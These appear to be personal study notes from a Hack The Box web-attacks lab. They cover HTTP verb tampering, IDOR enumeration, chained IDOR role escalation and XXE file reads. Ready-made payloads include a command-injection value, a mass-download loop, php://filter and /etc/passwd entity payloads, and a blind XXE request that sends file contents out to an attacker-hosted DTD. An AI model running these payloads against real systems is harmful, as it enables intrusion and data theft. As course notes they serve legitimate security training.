### HTTP Verb Tampering
##### 1
The `HTTP` protocol works by accepting various HTTP methods as `verbs` at the beginning of an HTTP request. Depending on the web server configuration, web applications may be scripted to accept certain HTTP methods for their various functionalities and perform a particular action based on the type of the request.
![[Pasted image 20261214195636.png]]
HEAD behaves similarly to GET, except the server doesn't return the response body.

Check what verb does the site accepts
```
curl -i -X OPTIONS http://SERVER_IP:PORT/
```

##### 2
Bypassing Security Filters

Sometimes there's a security filter which can be bypassed such as Change The Request Body and that is it.
But the steps are first you need to identify what is being considered a malicious request then bypass it
```
file%3b+cp+/flag.txt+./
```

### IDOR (Insecure Direct Object Reference)

##### 1
Identifying IDOR
Always look into URLs, APIs and HTTP Requests.

Look into JavaScript Code given in the front-end (AJAX CALLS)

Also try to make different accounts with different roles/functions so that once you know the role of one account and you know what functions it performs, You can apply the same logic on the 2nd account aswell because now you know what exists.

##### 2
Mass IDOR 
```
url="http://SERVER_IP:PORT" for i in {1..10}; do for link in $(curl -s "$url/documents.php?uid=$i" | grep -oP "/documents.*?.pdf"); do wget -q $url/$link done done
```

##### 3
Encryption/Hashing
Sometimes there are some parameters that are either hashed or encrypted such as 
```
c4ca4238a0b923820dcc509a6f75849b
```

You can check out the js code if any. Other than that you can generate different responses and compare the values. 
such as 
```
e1ghtynine@htb[/htb]$ echo -n 1 | md5sum

c4ca4238a0b923820dcc509a6f75849b -
```
So this tells us that id is md5 hashed so we can do it for 2,3,4.... so on.


##### 4
IDOR in APIS
```
PUT /profile/api.php/profile/1 HTTP/1.1
Host: 154.57.164.72:34824
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.72:34824/profile/index.php
Content-type: application/json
Content-Length: 208
Origin: http://154.57.164.72:34824
DNT: 1
Connection: keep-alive
Cookie: role=employee
Priority: u=0

{"uid":1,"uuid":"40f5888b67c748df7efba008e7c2f9d2","role":"employee","full_name":"Amy Lindon","email":"a_lindon@employees.htb","about":"A Release is like a boat. 80% of the holes plugged is not good enough."}
```

To get the uid of 5 I can do 

```
GET /profile/api.php/profile/5 HTTP/1.1
Host: 154.57.164.72:34824
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.72:34824/profile/index.php
Content-type: application/json
Content-Length: 208
Origin: http://154.57.164.72:34824
DNT: 1
Connection: keep-alive
Cookie: role=employee
Priority: u=0

{"uid":1,"uuid":"40f5888b67c748df7efba008e7c2f9d2","role":"employee","full_name":"Amy Lindon","email":"a_lindon@employees.htb","about":"A Release is like a boat. 80% of the holes plugged is not good enough."}
```

Channing IDOR

GET Info -> Edit Info.

```
{"uid":"10","uuid":"bfd92386a1b48076792e68b596846499","role":"staff_admin","full_name":"admin","email":"admin@employees.htb","about":"Never gonna give you up, Never gonna let you down"}
```

Then Use this info in PUT request.

### XXE
`XML External Entity (XXE) Injection` vulnerabilities occur when XML data is taken from a user-controlled input without properly sanitizing or safely parsing it, which may allow us to use XML features to perform malicious actions


##### 1
LFI XXE

First step is to identify to XML. Fill your POST data and send it. Check in burp whether it's XML or something else.
Then 

-`note which elements are being displayed, such that we know which elements to inject into`

Then define your own DTD
```
<!DOCTYPE email [ <!ENTITY company "Inlane Freight"> ]>
```

And use it as &company; in the vulnerable field.

```
<!DOCTYPE email [ <!ENTITY company SYSTEM "file:///etc/passwd"> ]>
```

```
<!DOCTYPE email [
  <!ENTITY company SYSTEM "php://filter/convert.base64-encode/resource=index.php">
]>
```

![[Pasted image 20261215015035.png]]
RCE


#### Task
![[Pasted image 20261215015935.png]]
Email field is vulnerable.

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY abc SYSTEM "php://filter/convert.base64-encode/resource=connection.php">
]>
<root>
<name>abc</name>
<tel>252525252</tel>
<email>
&abc;</email>
<message>dada</message>
</root>
```

Worked.

### Advance LFI
CDATA stands for Character Data.

It tells the XML parser:

"Treat the content inside this section as raw character data instead of interpreting it as XML markup."


https://haft.fr/Offensive-Security/HTB/CPTS--and--CWES-Notes/web-attacks#xml-external-entity-xxe-injection

CDATA
BLIND XXE

```
POST /submitDetails.php HTTP/1.1
Host: 10.129.234.170
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://10.129.234.170/
Content-Type: text/plain;charset=UTF-8
Content-Length: 496
Origin: http://10.129.234.170
DNT: 1
Connection: keep-alive
Priority: u=0

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY % begin "<![CDATA["> <!-- prepend the beginning of the CDATA tag -->
  <!ENTITY % file SYSTEM "file:///flag.php"> <!-- reference external file -->
  <!ENTITY % end "]]>"> <!-- append the end of the CDATA tag -->
  <!ENTITY % xxe SYSTEM "http://10.10.15.122:8000/xxe.dtd"> <!-- reference our external DTD -->
  %xxe;
]>
<root>
<name>abc</name>
<tel>252525252</tel>
<email>
&joined;</email>
<message>dada</message>
</root>
```


### Blind Data Exfiltration
https://academy.hackthebox.com/app/module/134/section/1207

Automated OOB Exfiltration == XXEinjector
```
ruby XXEinjector.rb --host=[tun0 IP] --httpport=8000 --file=/tmp/xxe.req --path=/etc/passwd --oob=http --phpfilter
```